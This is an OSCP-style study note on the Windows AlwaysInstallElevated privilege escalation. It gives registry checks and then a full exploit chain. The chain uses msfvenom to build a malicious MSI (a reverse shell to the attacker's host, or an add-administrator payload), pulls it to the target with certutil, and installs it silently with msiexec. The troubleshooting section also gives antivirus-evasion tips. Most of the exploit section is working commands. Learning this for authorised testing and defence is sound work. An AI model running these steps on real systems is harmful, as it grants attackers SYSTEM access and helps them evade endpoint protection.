---
tags: [oscp, privesc, windows, alwaysinstallelevated, msi]
aliases: [AlwaysInstallElevated]
---

# :LiBomb: AlwaysInstallElevated

Back to [[00 - Service Misconfigs Index]]

A policy that, when enabled, makes **any `.msi` install as SYSTEM** — even when launched by a low-priv user. Two registry values must both be `1`. One of the fastest exam wins when present.

## :LiSearch: Detect (two commands)
```cmd
reg query HKCU\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated

reg query HKLM\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```
> [!success] Exploitable only if **BOTH** return `AlwaysInstallElevated    REG_DWORD    0x1`.
> If only one is `1`, it does **not** work.

PowerUp: `Get-RegistryAlwaysInstallElevated` (returns `True`).

## :LiListOrdered: Exploit

### 1. Build a malicious MSI on Kali
```bash
:: reverse shell MSI
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<KALI> LPORT=443 -f msi -o evil.msi

:: or add-admin (no listener needed)
msfvenom -p windows/x64/exec CMD="net localgroup administrators <user> /add" -f msi -o evil.msi
```
Match arch: use `windows/x64/...` on 64-bit, `windows/...` (x86) on 32-bit.

### 2. Transfer to target (see [[99 - Windows PrivEsc Playbook]])
```cmd
certutil -urlcache -f http://<KALI>/evil.msi C:\Windows\Temp\evil.msi
```

### 3. Install it silently
```cmd
msiexec /quiet /qn /i C:\Windows\Temp\evil.msi
```
Catch the SYSTEM shell (listener) or use the new admin account.

### PowerUp one-liner alternative
```powershell
. .\PowerUp.ps1

:: generates an MSI that prompts to add a user
Write-UserAddMSI
```

## :LiTriangleAlert: Common errors & fixes

> [!bug] `msiexec` returns instantly, nothing happens
> - MSI **arch mismatch** (x86 MSI on x64 or vice-versa). Rebuild with the right `-p`.
> - Policy not actually set on **both** hives — re-check the two `reg query` results.
> - AV removed the MSI. Rename / drop to `C:\Windows\Temp\`, rebuild, or use the `exec` (add-admin) payload which is less signatured.

> [!bug] Reverse shell MSI doesn't connect
> Listener/IP/port/firewall checklist. Prefer the **add-admin** MSI (`exec` payload) — no network needed, then log in with evil-winrm/RDP.

> [!bug] `This installation is forbidden by system policy`
> Ironically means elevation path is blocked for that MSI. Try the add-user MSI, or confirm both keys again; some hardened boxes set HKLM but not HKCU.

> [!bug] Need a GUI/interactive install but only have a shell
> Use `/quiet /qn` (silent). The add-admin `exec` payload runs without UI.

## :LiRefreshCw: If not set
This needs both keys = 1, which is uncommon. If absent → [[Weak Service Permissions]], [[03 - Token Privileges Overview|token privileges]], or [[04 - Windows Credential Hunting]].

## :LiLibrary: References
- msfvenom: `https://www.offsec.com/metasploit-unleashed/msfvenom/`
- PowerUp: `https://github.com/PowerShellMafia/PowerSploit`
- HackTricks AlwaysInstallElevated: `https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation`
